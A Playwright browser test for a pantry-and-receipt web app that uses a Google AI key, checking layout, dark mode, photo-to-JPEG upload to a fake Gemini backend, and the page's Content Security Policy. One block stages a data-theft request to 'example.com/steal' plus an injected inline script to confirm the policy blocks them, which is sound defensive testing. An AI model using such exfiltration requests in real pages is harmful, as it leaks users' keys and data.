// Opens version 3 in a real Chromium browser from a small local web server. Google AI and the Google sign-in script are fake.
// It checks the connection lock (CSP), a real photo file, the phone width and dark mode, and it can save pictures.
// Run: CHROMIUM=<path of chromium> NODE_PATH=<folder with playwright-core> node web-google-ai-key/tests/browser-check.mjs [picture folder]
import { createRequire } from 'module'; import http from 'http'; import fs from 'fs'; import path from 'path'; import { fileURLToPath } from 'url'; import assert from 'assert';
const require = createRequire(process.env.NODE_PATH ? process.env.NODE_PATH + '/x.js' : import.meta.url); const { chromium } = require('playwright-core');
const here = path.dirname(fileURLToPath(import.meta.url)), root = path.join(here, '..', '..'); const { makeGemini, json, HOST } = createRequire(import.meta.url)('./fake-gemini.js');
const out = process.argv[2]; let pass = 0; const ok = (c, m) => { assert.ok(c, m); pass++; console.log('  ok -', m); };
const srv = http.createServer((q, r) => { const f = path.join(root, decodeURIComponent(q.url.split('?')[0]).replace(/\/$/, '/index.html')); if (!f.startsWith(root) || !fs.existsSync(f)) { r.writeHead(404); r.end(); return; } r.writeHead(200, { 'Content-Type': { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css' }[path.extname(f)] || 'text/plain' }); r.end(fs.readFileSync(f)); }).listen(0);
await new Promise(r => srv.on('listening', r)); const base = `http://localhost:${srv.address().port}/web-google-ai-key/`;
const b = await chromium.launch({ executablePath: process.env.CHROMIUM, args: ['--no-sandbox', '--headless=shell'], headless: true });
const ai = makeGemini(), csp = [], errs = [], other = [];
async function open(w, h, scheme = 'light') { const c = await b.newContext({ viewport: { width: w, height: h }, colorScheme: scheme, deviceScaleFactor: 1 }); const p = await c.newPage();
  p.on('console', m => { const t = m.text(); if (/Content Security Policy|violates/.test(t)) csp.push(t); }); p.on('pageerror', e => errs.push(e.message));
  await p.route(u => !u.href.startsWith('http://localhost') && !u.href.startsWith('blob:') && !u.href.startsWith('data:'), async (rt) => { const q = rt.request(), u = q.url();
    if (u.startsWith(HOST)) { if (q.method() === 'OPTIONS') return rt.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' } }); const a = ai.answer(u, q.headers(), q.postData()); return rt.fulfill({ status: a.status, contentType: 'application/json', headers: { 'access-control-allow-origin': '*' }, body: JSON.stringify(a.body) }); }
    if (u.startsWith('https://accounts.google.com/gsi/client')) return rt.fulfill({ contentType: 'text/javascript', body: 'window.__gsi=1' });
    if (u.includes('fonts.g')) return rt.abort(); other.push(u); return rt.abort(); });
  await p.goto(base + '?demo'); await p.waitForSelector('#pantryList .pitem'); return p; }
const flat = async (p, m) => ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), m);
const pic = (p, n) => out ? p.screenshot({ path: path.join(out, n + '.png'), fullPage: false }) : 0;
const p = await open(390, 844);
await flat(p, 'phone, Pantry: nothing is wider than the screen'); await pic(p, '1-pantry');
await p.click('[data-tab=import]'); await p.click('[data-act=aiSample]'); await flat(p, 'phone, sample receipt fits'); await p.locator('#aiPaper').scrollIntoViewIfNeeded(); await pic(p, '2-receipt'); await p.locator('#review').scrollIntoViewIfNeeded(); await pic(p, '3-review');
await p.click('[data-tab=meals]'); await p.click('button[data-act=aiIdeas]'); await p.waitForSelector('#aiIdeas article'); await flat(p, 'phone, sample ideas fit'); await p.locator('#aiCard').scrollIntoViewIfNeeded(); await p.evaluate(() => document.querySelector('#aiCard').scrollIntoView()); await pic(p, '4-ideas');
await p.click('#setBtn'); await p.click('[data-act=setTab][data-v=ai]'); await flat(p, 'phone, AI key page fits'); await pic(p, '5-key');
await p.fill('#aiKey', ai.GOOD); await p.click('#aiSave'); await p.waitForSelector('[data-act=aiRemove]'); ok(ai.calls.length === 1, 'the connection lock lets the page talk to Google AI'); await pic(p, '6-key-added');
await p.click('[data-act=close]'); await p.click('[data-tab=import]');
const png = await p.evaluate(() => { const c = document.createElement('canvas'); c.width = 3000; c.height = 4000; c.getContext('2d').fillText('MILK 3.99', 50, 50); return c.toDataURL('image/png').split(',')[1]; });
ai.next.push(json({ is_receipt: true, store: 'Shop', items: [{ name: 'Whole milk', quantity: 1, unit: 'gal', category: 'Dairy & Eggs', is_food: true }] }));
await p.setInputFiles('#picIn', { name: 'r.png', mimeType: 'image/png', buffer: Buffer.from(png, 'base64') }); await p.waitForSelector('#revNote');
const img = ai.calls.at(-1).body.contents[0].parts[0].inlineData; ok(img.mimeType === 'image/jpeg' && Buffer.from(img.data, 'base64').subarray(0, 2).toString('hex') === 'ffd8' && await p.inputValue('#review .rn') === 'Whole milk', 'a real photo file becomes a JPEG, goes to the AI, and gives a list');
ok(csp.length === 0, 'the page itself breaks no rule of the connection lock');
const blocked = await p.evaluate(async () => { const r = {}; try { await fetch('https://example.com/steal?k=1'); r.fetch = 'open'; } catch (e) { r.fetch = 'blocked'; }
  r.img = await new Promise(s => { const i = new Image(); let v = 'blocked'; document.addEventListener('securitypolicyviolation', () => s('blocked')); i.onload = () => s('open'); i.src = 'https://example.com/x.png'; setTimeout(() => s(v + '?'), 1000); });
  const s = document.createElement('script'); s.textContent = 'window.__inline=1'; document.body.append(s); r.inline = window.__inline ? 'open' : 'blocked'; return r; });
ok(blocked.fetch === 'blocked' && blocked.img === 'blocked' && blocked.inline === 'blocked' && !other.some(u => u.includes('example.com')), 'the connection lock stops data to another site, a picture from another site, and added script text');
const d = await open(1280, 860); await d.click('[data-tab=meals]'); await d.click('button[data-act=aiIdeas]'); await d.waitForSelector('#aiIdeas article'); await flat(d, 'computer, ideas fit'); await pic(d, '7-computer');
const k = await open(390, 844, 'dark'); await k.click('#setBtn'); await k.click('[data-act=setTab][data-v=ai]'); await pic(k, '8-dark');
ok(errs.length === 0, 'no script errors' + errs.join()); console.log(`All ${pass} checks passed.`); await b.close(); srv.close();
